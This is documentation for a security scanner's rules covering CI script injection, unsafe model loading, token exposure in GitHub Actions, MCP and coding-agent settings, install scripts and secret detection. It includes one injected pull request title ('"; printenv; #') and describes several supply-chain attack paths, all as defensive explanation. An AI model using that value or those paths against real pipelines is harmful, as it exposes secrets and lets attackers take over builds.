The `ci-script-injection` rule reports, once per file, CI pipelines outside GitHub Actions that paste a value a pull request's author chooses, such as a commit message, a branch name, or a title, into a script's text before the shell runs it. A pull request whose title or commit message is `"; printenv; #` then runs its own commands, here printing every secret the pipeline holds, in the pipeline, with the pipeline's secrets and its access to publish and deploy. `workflow-risk` reads GitHub Actions' `${{ }}` expressions the same way.

| System | Read |
| --- | --- |
| Azure Pipelines | `$(Build.SourceVersionMessage)`, `$(System.PullRequest.SourceBranch)`, `$(Build.RequestedFor)`, and `$(Build.RequestedForEmail)` macros, and `${{ variables['Build.SourceVersionMessage'] }}`, in `script`, `bash`, `pwsh`, `powershell`, and `inlineScript` steps, in `azure-pipelines*.yml`, `.azure-pipelines`, `.azuredevops`, and `pipelines` folders |
| Jenkins | `${env.CHANGE_TITLE}`, `${CHANGE_BRANCH}`, `$CHANGE_AUTHOR`, and the GitHub and GitLab pull request plugins' `ghprbPullTitle`, `ghprbSourceBranch`, `ghprbCommentBody`, `gitlabMergeRequestTitle`, and `gitlabSourceBranch`, in the double-quoted Groovy strings that `sh`, `bat`, `powershell`, and `pwsh` steps run, in Jenkinsfiles and shared library `vars` |
| Drone and Woodpecker | `${DRONE_COMMIT_MESSAGE}`, `${DRONE_PULL_REQUEST_TITLE}`, `${DRONE_SOURCE_BRANCH}`, `${DRONE_COMMIT_BRANCH}`, `${DRONE_COMMIT_AUTHOR}`, and Woodpecker's `${CI_COMMIT_MESSAGE}`, `${CI_COMMIT_PULL_REQUEST_TITLE}`, `${CI_COMMIT_SOURCE_BRANCH}`, and `${CI_COMMIT_AUTHOR}`, in `commands` |
| CircleCI | `<< pipeline.trigger_parameters... >>` parameters that hold a commit message, branch, ref, or title, and `<< pipeline.git.commit.subject >>` and `body`, in `run` steps |

These are not reported:

- Values passed through environment variables, such as Azure's `env:` block, Jenkins' single-quoted `sh '...'` and escaped `\${...}`, and Drone's `$${...}` and `$VAR`, which the shell reads as data.
- The same values outside scripts, such as an Azure step's `displayName`, a Jenkins `echo` or build description, and a Drone `when` condition.
- Values the author does not choose, such as `$(Build.BuildId)`, comment lines, and GitHub Actions workflows, which `workflow-risk` reads.
- Test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 137 CI files from the corpora behind the other rules and from projects that ship Azure Pipelines, Jenkins, Drone, Woodpecker, and CircleCI configurations, such as Woodpecker, Drone and its plugins, Harness, Jenkins X, the Jenkins Kubernetes operator, Azure's AzCopy and container networking, hcsshim, Terragrunt, Terraform, and Pulumi, the rule reports none. None of them paste these values into scripts, so its recall rests on its tests.

## Model Files That Run Code

### `rules.untrustedModelCode.enabled`

The `untrusted-model-code` rule warns, once per file, about model loading that runs code from the model's files. There are two ways this happens. With `trust_remote_code` on, Hugging Face libraries download and run the Python files in a model's or dataset's repository. Pickled checkpoints and arrays can run any code when they are loaded. Whoever can change those files can then run their own code in the process with its data and credentials: the model's publisher, someone who takes over their account, or anyone who can replace a file in storage or a download cache.

| Loader | Read |
| --- | --- |
| Hugging Face Transformers, Datasets, sentence-transformers, vLLM, and other Python loaders | `trust_remote_code=True`, and `"trust_remote_code": True` in keyword dictionaries |
| vLLM, SGLang, Text Generation Inference, and lm-evaluation-harness commands | `--trust-remote-code` and `--trust_remote_code`, and `trust_remote_code=True` in `--model_args`, in shell scripts, Dockerfiles, Compose and Kubernetes files, and Makefiles |
| Settings files and environment variables | `trust_remote_code: true` in YAML, JSON, and TOML, and `TRUST_REMOTE_CODE=true` |
| PyTorch | `weights_only=False`, which `torch.load` used by default before PyTorch 2.6 |
| NumPy | `allow_pickle=True` on a load call |
| Keras | `safe_mode=False` on a load call, and `keras.config.enable_unsafe_deserialization()` |

These are not reported:

- Safe settings and defaults, such as `trust_remote_code=False`, `weights_only=True`, `np.save(..., allow_pickle=True)`, and `--trust-remote-code=false`.
- `trust_remote_code` within five lines of a `revision` or `code_revision` pinned to a 40-character commit hash, whose code can be reviewed and does not change.
- Plain `weights_only = False` or `trust_remote_code = True` assignments, which set a variable.
- Imports, class and function definitions, comment lines, Python docstrings, and help text or messages that name a setting.
- Notebooks, documentation, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 69,500 Python, shell, and settings files from 149 machine learning and LLM packages, the rule reports 899 files. Every one sets one of these options:
- 744 are training and evaluation configs and model adapters in XTuner (608) and OpenCompass (136), which turn on `trust_remote_code` for each model they load.
- Most of the rest load models or datasets with `trust_remote_code` on, in FastChat, ms-swift, FunASR, AutoRound, lm-evaluation-harness, verl, SGLang, and others.
- 30 load checkpoints with `weights_only=False`, in Lightning, Composer, LitGPT, Flair, pyannote.audio, Stable Baselines3, and ESPnet's `safe_torch_load` helper.
- 10 load NumPy arrays with `allow_pickle=True`, in PaddleNLP and NeMo.

Projects built on these libraries can turn the rule off with `rules.untrustedModelCode.enabled: false`.

## Workflow Credential Exposure

### `rules.workflowCredentialExposure.enabled`

The `workflow-credential-exposure` rule reports, as high and once per file, GitHub Actions workflows that hand out their token. `workflow-risk` covers script injection, risky triggers, and broad permissions; this rule covers two ways the token leaves the job:

| Reported | Why |
| --- | --- |
| `actions/checkout` before v6 without `persist-credentials: false`, and `actions/upload-artifact` uploading the workspace, as `path: .`, `./`, or `${{ github.workspace }}`, from a version before v4.4 or with `include-hidden-files: true` | The artifact includes `.git/config`, where checkout saved the token, so anyone who can download the artifact can use the token while the run lasts, as in the ArtiPACKED reports of 2024. |
| `ACTIONS_ALLOW_UNSECURE_COMMANDS: true`, in `env:` or written to `$GITHUB_ENV` | It turns the deprecated `set-env` and `add-path` commands back on, so any text a step prints, such as a pull request title, can set environment variables and the path for later steps. |

Versions come from the action's ref, or from the comment after a commit hash, such as `# v4.1.1`. A checkout whose version cannot be read counts as one that saves the token, and an upload whose version cannot be read does not count. Like `workflow-risk`, the rule also checks workflow files matched by `ignorePaths`.

These are not reported:

- `actions/checkout@v6` and later, which keep the token outside the workspace, and checkouts with `persist-credentials: false`.
- `actions/upload-artifact@v4.4` and later without `include-hidden-files: true`, which leave `.git` out, and uploads of a build folder such as `dist/`.
- `ACTIONS_ALLOW_UNSECURE_COMMANDS: false`, files outside `.github/workflows`, example workflows, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 3,100 GitHub Actions workflows from the earlier corpora, the rule reports none. Most upload with `actions/upload-artifact` v4.4 or later, and `ACTIONS_ALLOW_UNSECURE_COMMANDS` appears only in Checkov's test fixtures, so detection is covered by the unit tests. An earlier version also flagged `secrets: inherit` passed to another repository's reusable workflow. That case was dropped: 75 of its 78 reports were organizations calling their own shared workflows, such as Cloud Posse's, and the rule cannot tell which repository a workflow belongs to.

## MCP Server Configuration

### `rules.mcpServerConfig.enabled`

The `mcp-server-config` rule reports, once per file, risks in the MCP server configurations that coding assistants and agents read from a repository:

| Reported | Severity | Why |
| --- | --- | --- |
| A token in `env`, in an `Authorization` or API key header, or in an argument such as `--api-key=...` | High | The token is committed to the repository. The finding names the setting, never the value, and tokens are read before redaction. |
| A server started with `npx`, `bunx`, `pnpm dlx`, or `uvx` without a version, or with `@latest`, or a Docker image with no tag, `latest`, and no digest | Warning | Every start runs whatever was published last, with the tokens, files, and tools the server is given. |
| A remote server's `url` over plain `http://` to a host other than this machine | Warning | Anyone on the network can read the requests and change the tool results the model acts on. |

It reads `.mcp.json`, `claude_desktop_config.json`, `.cursor/mcp.json`, `.vscode/mcp.json`, `.roo/mcp.json`, `.amazonq/mcp.json`, `.kiro/settings/mcp.json`, `.windsurf/mcp_config.json`, Cline's `cline_mcp_settings.json`, and `mcp_settings.json`. It also reads `mcp.json`, `mcp-config.json`, `mcp_servers.json`, and `.gemini/settings.json` when they have an `mcpServers` or `servers` key. Like `secret-in-diff`, it also checks files matched by `ignorePaths`.

These are not reported:

- Tokens read from the environment or the client's prompts, such as `${GITHUB_TOKEN}`, `${env:GITHUB_TOKEN}`, or `${input:github_token}`, and the placeholders and test values that `deployment-env-secret` skips.
- Packages pinned to a version, such as `@modelcontextprotocol/server-github@2025.4.8` or `mcp-server-fetch==2025.1.17`, images pinned to a tag or digest, local servers such as `node ./build/index.js`, and `http://` URLs to `localhost` or `127.0.0.1`.
- Example, sample, demo, fixture, and documentation configurations, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 51 MCP configurations from 31 MCP servers, SDKs, and clients and the earlier corpora, the rule reports 5. Each one starts a server package without a fixed version: Blender MCP's Codex plugin, Continue's test sandbox through `mcp-remote`, two AWS Labs configurations with `@latest`, and ExecuteAutomation's Playwright server. None of these configurations commits a token or uses plain HTTP, so those checks rest on the unit tests.

## Coding Agent Approvals

### `rules.agentAutoApprove.enabled`

The `agent-auto-approve` rule reports coding agent settings committed to the repository that let the agent run commands without asking. Everyone who opens the repository with that agent gets these settings. Instructions hidden in an issue, a dependency, a web page, or a file the agent reads can then run commands on their machines with their credentials.

| Agent | Run commands and change files without asking (high) | Run any shell command without asking (warning) |
| --- | --- | --- |
| Claude Code, in `.claude/settings.json` and `.claude/settings.local.json` | `"defaultMode": "bypassPermissions"` | `"Bash"` or `"Bash(*)"` in `allow` |
| Gemini CLI, in `.gemini/settings.json` | `"approvalMode": "yolo"` | `"run_shell_command"` with no command in `tools.allowed` |
| Codex, in `.codex/config.toml` | `sandbox_mode = "danger-full-access"` | |
| VS Code agent mode, in `.vscode/settings.json` and `.code-workspace` files | `"chat.tools.autoApprove": true` and `"chat.tools.global.autoApprove": true` | A `"/.*/": true` entry under `chat.tools.terminal.autoApprove` |
| Cursor CLI, in `.cursor/cli.json` | | `"Shell(*)"` in `allow` |
| Aider, in `.aider.conf.yml` | `yes-always: true` | |

Like `workflow-risk`, the rule also checks files matched by `ignorePaths`.

These are not reported:

- Specific commands, such as `Bash(npm test:*)`, `run_shell_command(git status)`, or a terminal approval for `npm test`, and the same entries under `deny`.
- Default permission modes such as `acceptEdits`, and Codex's `workspace-write` sandbox.
- Other settings in these files, settings files of other tools, example, template, and documentation folders, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 42 coding agent settings files from popular open-source projects, 8 for Claude Code, 32 for VS Code, 1 for Gemini CLI, and Aider's sample configuration, the rule reports none. The Claude Code settings allow only specific commands, such as `Bash(npm test:*)` and `Bash(go test:*)`, so detection is covered by the unit tests.

## Package Install Scripts

### `rules.packageInstallScript.enabled`

The `package-install-script` rule warns, once per file, about install scripts added to packages that others install. These scripts run code on the machine of everyone who installs the package, before they use it and with their files and credentials. Malware spreads this way: the Shai-Hulud worm and the compromised nx releases both used `postinstall` on npm in 2025.

| Ecosystem | Read |
| --- | --- |
| npm, pnpm, Yarn, and Bun | `preinstall`, `install`, and `postinstall` in the `scripts` of a `package.json` |
| Python | `cmdclass` entries that replace `install`, `develop`, or `egg_info` in a `setup.py`, as `cmdclass={"install": ...}` or `cmdclass["install"] = ...` |

These are not reported:

- `package.json` files with `"private": true` or `workspaces`, which are never published.
- Scripts that only build or fetch a native addon's own binary, set up Git hooks, apply patches, or print a message, such as `node-gyp rebuild`, `node-gyp-build`, `prebuild-install`, `node-pre-gyp`, `cmake-js`, `pkg-prebuilds-verify`, `husky`, `patch-package`, and `echo`, also after `cross-env NAME=value`.
- Other scripts, such as `prepare`, `build`, and `test`, and `setup.py` build hooks such as `build_ext`.
- Packages under `node_modules`, `vendor`, and `third_party`, files whose path names development, local, test, CI, example, sample, or demo packages, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 211 npm package manifests, chosen to include about 70 packages known to build or download binaries, and 414 `package.json` and `setup.py` files from the earlier corpora, the rule reports 47:
- 42 are npm packages whose install scripts download or build binaries, or print notices, such as esbuild, puppeteer, cypress, core-js, nx, Sentry's CLI, node-sass, and the image optimizer `*-bin` packages.
- uWSGI's `setup.py` replaces `install` to compile its C server.
- 4 are app and editor extension roots that are not published to npm but are not marked `"private": true`, which the rule cannot tell apart. Add `"private": true` to such packages, which also keeps them from being published by mistake.

## Self-Hosted Runners for Pull Requests

### `rules.selfHostedPrRunner.enabled`

The `self-hosted-pr-runner` rule warns, once per file, about GitHub Actions workflows that run `pull_request` jobs on self-hosted runners. Pull requests from forks then run their own code on your machine. By default GitHub asks a maintainer to approve the run only for first-time contributors, and code that runs there can stay on the machine, read the secrets and caches of later jobs, and reach the network the runner is in, as in the 2024 attacks on PyTorch's runners.

It reads workflows in `.github/workflows` triggered by `pull_request`, in any of its forms, such as `on: pull_request`, `on: [push, pull_request]`, or `pull_request:` under `on:`, and jobs whose `runs-on` names the `self-hosted` label, inline, as a list on the lines below, or through `${{ matrix.<name> }}` and a matrix entry with it. `pull_request_target` runs the base branch's code, and `workflow-risk` reports checking out pull request code under it.

These are not reported:

- Jobs whose `if:` keeps fork pull requests out or waits for a maintainer, such as `github.event.pull_request.head.repo.full_name == github.repository`, `! github.event.pull_request.head.repo.fork`, a label such as `ok-to-test`, `author_association`, or another event than `pull_request`.
- Jobs and runners kept to a named repository, such as `runs-on: ${{ github.repository == 'acme/app' && 'ubuntu-latest' || fromJSON('["self-hosted"]') }}` or an earlier job's output such as `is-ent-repo`, as projects with a private enterprise copy do.
- GitHub-hosted runners, runner groups and labels without `self-hosted`, which the rule cannot tell apart from larger GitHub-hosted runners, runners given as inputs or outputs, and comments.
- Example, sample, demo, template, and fixture workflows, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 3,104 GitHub Actions workflows from the earlier corpora, 47 of them naming self-hosted runners, the rule warns about 4: three Checkov workflows that run pull request checks on runners labelled `self-hosted` and `public`, and Microsoft's hcsshim, whose Windows tests run on a self-hosted pool through the matrix. HashiCorp's Vault and Nomad workflows pick self-hosted runners only for their enterprise repositories and are not reported; an earlier pass matched one Vault job kept to the enterprise repository by an earlier job's output, which is skipped now.

## Workflow Artifact Poisoning

### `rules.workflowArtifactPoisoning.enabled`

The `workflow-artifact-poisoning` rule reports, once per file, GitHub Actions workflows triggered by `workflow_run` that unpack the triggering run's artifacts into the workspace, over the code they checked out. A `workflow_run` workflow runs with the repository's secrets and a write token, but the run that triggered it may come from a pull request from a fork, which can change its own copy of that workflow to upload any files under the expected artifact name. Unpacked into the workspace, those files can replace the repository's scripts, actions, or build files.

| Download | Read |
| --- | --- |
| `actions/download-artifact` | `run-id` from `github.event.workflow_run`, with no `path`, `path: .`, or `path: ${{ github.workspace }}` |
| `dawidd6/action-download-artifact` | No `path`, `.`, or the workspace |
| GitHub CLI | `gh run download` for the triggering run without `--dir` |
| REST API | `downloadArtifact` or `listWorkflowRunArtifacts` in a script, then `unzip` without `-d` or with `-d .` |

The finding is high when a later step runs code from the workspace, such as a local action (`uses: ./...`), a script (`./scripts/post.sh`), or a build tool such as `npm`, `make`, `python`, or `gradle`, and a warning when the workflow only checked out code that the artifacts can replace.

These are not reported:

- Artifacts unpacked into a separate directory, such as `path: ${{ runner.temp }}/artifacts`, `gh run download --dir /tmp/results`, or `unzip -d pr`.
- Workflows that check out no code and run nothing from the workspace.
- Jobs and workflows limited to runs from this repository's branches, such as `if: github.event.workflow_run.event == 'push'` or a check of `workflow_run.head_repository`.
- Artifacts of other runs that the workflow picks itself, workflows with other triggers, and example and fixture workflows.

On 3,104 GitHub Actions workflows from the earlier corpora, 43 of them triggered by `workflow_run` and 17 of those downloading artifacts, the rule reports one, as high: a pull request linter that unpacks a pull request run's artifact into the workspace and then runs a Python script and local actions from the checkout. The others unpack artifacts into a separate directory, check out no code, or handle only runs from pushes.

## Privileged Pull Request Checkout

### `rules.privilegedPrCheckout.enabled`

The `privileged-pr-checkout` rule reports, once per file, GitHub Actions workflows triggered by `pull_request_target`, `issue_comment`, or `workflow_run` that fetch a pull request's code with commands. These workflows run with the repository's secrets and a write token, and anyone can start them from a fork or a comment. `workflow-risk` already reports `actions/checkout` with a pull request `ref`; this rule reads the other ways in:

- `gh pr checkout` and `hub pr checkout`.
- `git fetch` of `pull/<number>/head` or `pull/<number>/merge`, including numbers given as `${{ }}` expressions.
- `git checkout`, `switch`, `reset --hard`, `merge`, or `pull` of `github.event.pull_request.head.sha` or `head.ref`, `github.head_ref`, or a `head_sha`.
- `git clone` of the pull request's head repository.

The finding is high when a later step runs code from the workspace, such as a local action, a script, or a build tool such as `make`, `npm`, or `go`, and a warning when the workflow only reads the code, as linters and scanners do, which the pull request's own settings can still lead.

These are not reported:

- Workflows that let only maintainers start the job: a check of `author_association`, team membership, or a collaborator permission lookup, an approval label such as `ok-to-test`, or a pull request from this repository's own branches.
- `pull_request` workflows, which give fork pull requests no secrets, and other git and `gh` commands, such as `gh pr view` or `git fetch origin main`.
- Comments, and example and fixture workflows.

On 3,104 GitHub Actions workflows from the earlier corpora, 294 of them with these triggers, four fetch pull request code with commands, and the rule warns about one: a `pull_request_target` workflow that checks out a pull request with `gh pr checkout` and scans it with Semgrep. The other three check team membership or the commenter's association first.

## Unpinned Remote Sources

### `rules.unpinnedRemoteSource.enabled`

The `unpinned-remote-source` rule warns, once per file, about code pulled from a reference that moves. Whoever can push to that branch, or publish a new version of that module, changes what runs here without an edit to this repository and without a review. Tags can be moved too, so a commit SHA is the only fixed reference, but a branch moves with every push. `unpinned-action` reads GitHub Actions; this rule reads the other places that fetch code by name:

- Terraform and Terragrunt `module`, `terraform`, `unit`, and `stack` blocks whose git source has no `ref` or names a branch, such as `?ref=main`, registry modules without a `version`, and `tfr://` sources without `?version=`.
- pre-commit hooks with `rev:` set to a branch, such as `master` or `main`, which run on every developer's machine and in CI.
- GitLab CI `include:` entries: `remote:` URLs without a commit SHA, `project:` includes without a `ref` or on a branch, and CI/CD `component:` entries without a version or at `~latest`.

Tags and commit SHAs, registry modules with a `version`, local paths, templated sources such as `?ref=${var.version}`, pre-commit's `local` and `meta` repositories, tflint plugin blocks, and Terraform development, example, and test stacks are not reported.

On 21,917 Terraform, Terragrunt, pre-commit, and GitLab CI files from the earlier corpora, about 6,850 of them with module sources, 93 pre-commit configurations, and 92 GitLab CI files, the rule reports 39. 34 are one organization's workspace definitions that use its own workspace module from GitHub without a `ref`, 3 are Stratus Red Team attack techniques that use the AWS VPC registry module without a `version`, one is Apache Camel K's pre-commit hook at `rev: master`, and one is GitLab's own pipeline, which includes a remote file from another project's `main` branch. The other GitLab includes are pinned to a version or use a variable.

## Release Cache Poisoning

### `rules.releaseCachePoisoning.enabled`

The `release-cache-poisoning` rule warns, once per file, about GitHub Actions jobs that publish a release and restore a cache. Caches saved on the default branch are shared with every workflow that runs there and with the tags and releases made from it, so code that runs in any of those workflows can save an entry that the release job later restores: a pull request's code in a `pull_request_target` or `issue_comment` workflow, a script injection, or a compromised test dependency. The release then builds and publishes the planted files with its own credentials. In December 2024, attackers took over the Ultralytics package's releases this way, from a script injection in a `pull_request_target` workflow to a poisoned cache in the publishing workflow.

A job is a release job when it publishes, with `npm`, `pnpm`, or `yarn publish`, `twine upload`, `poetry`, `uv`, `flit`, or `hatch publish`, `cargo publish`, `gem push`, `dotnet nuget push`, Maven `deploy`, Gradle `publish`, `gh release create` or `upload`, `semantic-release`, `docker push` to a registry, GoReleaser's `release`, or an action such as `pypa/gh-action-pypi-publish`, `softprops/action-gh-release`, or `changesets/action`. In a workflow started only by a release or a tag, every job counts, since the others build what the publishing job ships. The rule reads these caches:

| Action | Restores a cache |
| --- | --- |
| `actions/cache`, `actions/cache/restore` | Always, unless `lookup-only: true` |
| `actions/setup-go` | From v4 by default, unless `cache: false` |
| `gradle/actions/setup-gradle`, `gradle/gradle-build-action` | By default, unless `cache-disabled: true` |
| `Swatinem/rust-cache` | Always |
| `actions/setup-node`, `setup-python`, `setup-java`, `setup-dotnet`, `denoland/setup-deno` | With `cache:` set |
| `ruby/setup-ruby`, `astral-sh/setup-uv` | With `bundler-cache: true` or `enable-cache: true` |
| `docker/build-push-action`, `docker/bake-action` | With `cache-from: type=gha` |

These are not reported:

- Release jobs without these caches, or with caching turned off.
- Workflows that also run for branches, pull requests, or a schedule, unless the job itself publishes, since they are checks that also run on tags.
- GoReleaser builds with `--snapshot` or a skipped publish, `docker push` to a registry a test starts on the runner, such as `localhost:5000`, comments, and example and fixture workflows.

On 2,756 GitHub Actions workflows from the earlier corpora, 158 of them with a publishing job, the rule reports 59 in 47 repositories, such as Argo CD, cert-manager's istio-csr, External Secrets, Flux's Flagger, Gin, Gitea, Jaeger, KEDA, Kiali, Podman, Prometheus Operator, Sealed Secrets, and tfsec. Nearly all restore `actions/setup-go`'s default cache or `actions/cache`, half of them in GoReleaser workflows, and a few restore `setup-node`'s, `setup-ruby`'s, or Docker's GitHub Actions cache.

## Spoofable Bot Checks

### `rules.spoofableBotCheck.enabled`

The `spoofable-bot-check` rule reports, once per file, `pull_request_target` and `workflow_run` workflows that decide a pull request comes from a bot by `github.actor` or `github.triggering_actor`, such as `if: github.actor == 'dependabot[bot]'`, the pattern many Dependabot auto-merge examples use. These workflows run with the base repository's secrets and a write token. `github.actor` is whoever caused the latest event, not the pull request's author: someone can open a pull request from a fork and then get a bot to push to it, such as Dependabot updating a dependency in their fork, an app they installed there, or a workflow on their fork with its own token, and the check passes for their pull request. The rule reads the check in `if:` conditions and expressions, either way round, and on `GITHUB_ACTOR` in scripts. The finding is high when the workflow then approves or merges pull requests, or checks out their code, and a warning otherwise.

These are not reported:

- Checks of who opened the pull request, `github.event.pull_request.user.login`, or that it comes from this repository, such as `github.event.pull_request.head.repo.full_name == github.repository`, in the same condition.
- Workflows that use `dependabot/fetch-metadata`, which itself checks that Dependabot opened the pull request and fails otherwise, so the steps after it do not run, unless `skip-verification: true` turns that off.
- Checks that only skip a bot, such as `github.actor != 'dependabot[bot]'`, `pull_request` and other triggers without the base repository's secrets, comments, and example workflows.

On 3,207 workflows from GitHub's code search that compare `github.actor` with a bot, about 1,050 of them in `pull_request_target` or `workflow_run` workflows, the rule reports 464 in 451 repositories: 309 high, in workflows that approve, merge, or check out the pull request, and 155 warnings. 391 trust Dependabot, 50 Renovate, and 26 `github-actions[bot]`. Of the workflows not reported, 352 rely on `dependabot/fetch-metadata` and 109 check the pull request's author or origin.

## Workflows Exposing Every Secret

### `rules.workflowAllSecrets.enabled`

The `workflow-all-secrets` rule warns, once per file, about GitHub Actions workflows and composite actions that expose every secret at once instead of the ones a step needs:

- `${{ toJSON(secrets) }}`, which hands every repository, environment, and organization secret the workflow can read to one step, often to an action that turns them all into environment variables.
- `secrets[...]` with a computed name, such as `secrets[format('{0}_TOKEN', matrix.registry)]` or `secrets[inputs.environment]`. GitHub cannot tell which secret such an expression needs, so it sends every secret to the runner.

Every action and script that runs in the job can then read all of them, so a compromised or malicious dependency gets every credential rather than the one it was given. The finding is high when the step also writes the secrets to a file or the log, with `echo`, `printf`, `cat`, `tee`, or a redirect, where GitHub's masking of single values can miss them once JSON escapes them.

These are not reported:

- Secrets named directly, such as `secrets.NPM_TOKEN` or `secrets['DEPLOY_KEY']`.
- A variable named `secrets` in a script, such as `secrets[name]` in `actions/github-script`, since only `${{ }}` expressions are read.
- Other contexts as JSON, such as `toJSON(github.event)`, comments, and example workflows.

On 691 workflows from GitHub's code search that use these forms, the rule reports 637 in 534 repositories: 634 pass `toJSON(secrets)`, 11 read secrets by a computed name, and 37 also write the secrets to a file or the log. In the earlier 3,104-workflow corpus, it reports one workflow, a pull request end-to-end test that passes every secret to a step.

## Unencrypted Git Sources

### `rules.insecureGitSource.enabled`

The `insecure-git-source` rule flags, once per file, code fetched over Git without encryption. The `http://` and `git://` transports neither encrypt the connection nor prove who the server is, so anyone on the network path, such as a shared Wi-Fi, a compromised router, or a hostile mirror, can hand back different code, which then runs in the build or the app. GitHub turned the unencrypted `git://` protocol off in 2022, but other hosts and mirrors still serve it. The rule reads:

| Form | Example |
| --- | --- |
| Git commands | `git clone`, `fetch`, `pull`, `submodule add`, and `remote add` or `set-url` with an `http://` or `git://` URL, in scripts, Dockerfiles, Makefiles, Jenkinsfiles, and CI pipelines |
| Submodules | `url = git://...` or `http://...` in `.gitmodules` |
| npm | `"git://github.com/owner/repo.git"` and `"git+http://..."` dependencies in `package.json` |
| Bundler | `git: "git://..."` and `:git => "http://..."` in Gemfiles and gemspecs |
| Cargo | `git = "git://..."` in `Cargo.toml` |
| Terraform | `source = "git::http://..."` module sources |

The finding is high, except for submodules alone, which are a warning: Git checks a submodule's pinned commit by its hash, so the connection can be read and blocked but not used to change the code.

These are not reported:

- `https://` and SSH URLs, such as `git@github.com:owner/repo.git`.
- `git config url."https://".insteadOf git://` rewrites, which fix old URLs, and the `repository`, `homepage`, and `bugs` fields of `package.json`, which only describe the package.
- Hosts on a local network: `localhost`, `127.0.0.1`, private addresses such as `10.0.0.0/8` and `192.168.0.0/16`, `host.docker.internal`, single-label names such as a Compose or Kubernetes service, and `.local`, `.internal`, `.lan`, `.svc`, `.test`, and `.example` hosts, as well as hosts a template or variable fills in, such as `${GIT_HOST}`.
- Comments, examples, tests, and documentation. Lockfiles and requirements files are left to `lockfile-source`.

On 4,350 files from GitHub's code search, in 3,081 repositories, that clone or depend on `http://` and `git://` URLs, the rule reports 2,940 in 2,134 repositories: 1,563 Dockerfiles, 1,107 shell scripts, 246 CI pipelines and other YAML files, and 9 package manifests. About half fetch over `git://` and half over `http://`, and most point at GitHub, which no longer serves `git://` at all, so those builds also fail. The files not reported use internal hosts, such as Compose and Kubernetes service names, private addresses, and templated hosts, or are examples and tests.

## Open Package Registries

### `rules.openPackageRegistry.enabled`

The `open-package-registry` rule flags, once per file, self-hosted registries that let anyone publish. Builds and clusters trust what they pull from their own registry, so whoever can push to it can replace an image, package, or chart with their own, which then runs in builds and in production with their access. The rule reads:

| Registry | Setting |
| --- | --- |
| Docker's registry | `image: registry:2` or `distribution/distribution` with no `REGISTRY_AUTH` or `auth:` section in the file |
| Verdaccio | `publish: $all` or `publish: $anonymous` in a package rule, in configs under a deployment path, since monorepos also run Verdaccio on a developer's machine or in CI to test publishing |
| pypiserver | `-a .` or `--authenticate .`, which turns authentication off, in commands, scripts, and Compose `command:` lists |
| ChartMuseum | its image with the upload API on and no `BASIC_AUTH_USER`, `BASIC_AUTH_PASS`, or bearer auth, and in a chart's values only with `DISABLE_API: false`, since the chart turns the API off by default |

These are not reported:

- Registries with a login, such as `REGISTRY_AUTH: htpasswd`, `publish: $authenticated`, a pypiserver password file with `-a update,download`, and ChartMuseum with basic or bearer auth or `DISABLE_API`.
- Docker pull-through caches, set with `REGISTRY_PROXY_REMOTEURL`, which only mirror another registry, and images that only name a registry host, such as `registry.acme.io/app`.
- Compose files and bare `.env` files outside a deployment path, development setups, CI pipelines, comments, examples, tests, and documentation.

On 4,407 files from GitHub's code search, in 3,183 repositories, that run these registries, the rule reports 332 in 281 repositories: 264 Docker registries without a login, 39 pypiserver setups with authentication off, 16 ChartMuseum deployments, and 14 Verdaccio registries open to anyone. They are Kubernetes manifests, Compose files under `infra` and `deploy` paths, Swarm stacks, and setup scripts. Most files are not reported because they are a repository's root Compose file, a Verdaccio config that a monorepo runs locally or in CI to test publishing, a chart's default values, or a registry with a login or a pull-through cache.

## Hidden Unicode

### `rules.hiddenUnicode.enabled`

The `hidden-unicode` rule reports added lines, and file names, that contain characters which are invisible or change the order text is displayed in:

- Bidirectional controls, U+202A to U+202E and U+2066 to U+2069, are reported as **high**. They can make code display differently from how it runs, as in the Trojan Source attacks (CVE-2021-42574).
- Invisible characters are reported as a **warning**: U+200B ZERO WIDTH SPACE, U+2060 WORD JOINER, the invisible operators U+2061 to U+2064, U+FEFF inside a file, the Hangul fillers U+115F, U+1160, U+3164, and U+FFA0, which are valid in identifiers yet render as nothing, and Unicode tag characters. They can hide text or a variable from a reviewer, including instructions aimed at AI tools.

Patches over `security.maxPatchBytes` are still scanned, like they are for `secret-in-diff`.

The message names each character by code point, and the comment shows hidden characters in file names as `\u{...}` escapes. A byte order mark at the very start of a file, the zero width joiners used by emoji and several scripts, the left-to-right, right-to-left, and Arabic letter marks, and the soft hyphen are not reported, because ordinary text uses them. Every file type is checked, documentation included. Translation catalogs (`.po`, `.pot`, `.xlf`, `.xliff`, `.strings`, `.stringsdict`, `.arb`) are only checked for tag characters, since right-to-left languages use direction controls and languages such as Khmer use zero width spaces between words.

## Secrets

### `rules.secretInDiff.enabled`

The `secret-in-diff` rule reports a high-risk finding, with the line number, when an added line contains a value in a format specific enough to be a real credential:

- GitHub tokens (`ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`)
- OpenAI-style API keys (`sk-`)
- AWS access key IDs (`AKIA`), except AWS's documented example, `AKIAIOSFODNN7EXAMPLE`
- Private keys: a `-----BEGIN ... PRIVATE KEY-----` header, including PGP key blocks, followed by base64 key material within the next six lines, or right after the header on the same line, as in a service account's JSON. A header alone, such as the constant a TLS library writes keys with or a check for it in a minified bundle, is not a key.

Private keys under `test/`, `tests/`, `testdata/`, `fixtures/`, `test-fixtures/`, `_fixture/`, `__tests__/`, `__mocks__/`, `spec/`, `examples/`, `samples/`, `demos/`, `docs/`, or `testcerts/`, in files matched by `rules.missingTests.testGlobs`, and in documentation (`.md`, `.mdx`, `.rst`, `.adoc`) are not reported, because tests and examples that show TLS or signing generate a throwaway key. Token formats are reported in every file.

Removed and unchanged lines are not reported. Patches over `security.maxPatchBytes` are still scanned for these formats, because a credential in a large vendored or generated file is still a leak. Broader patterns, such as long base64 strings and `password: ...` assignments, are still redacted but not reported, because lockfile hashes and type declarations would make them noisy.

The value never appears in the finding, the comment, or the annotation. Values matched by `security.redaction.allowlist` are neither redacted nor reported, which is how to keep a known test value from being flagged.

## Review Control Changes

The `review-control-change` rule always runs, and reports a warning when a pull request changes one of the files that decide how later pull requests are reviewed:

- `.github/CODEOWNERS`, `CODEOWNERS`, or `docs/CODEOWNERS`, added, edited, removed, or renamed. CODEOWNERS decides whose review GitHub requires for each path, and Prism Review names those owners in the review.
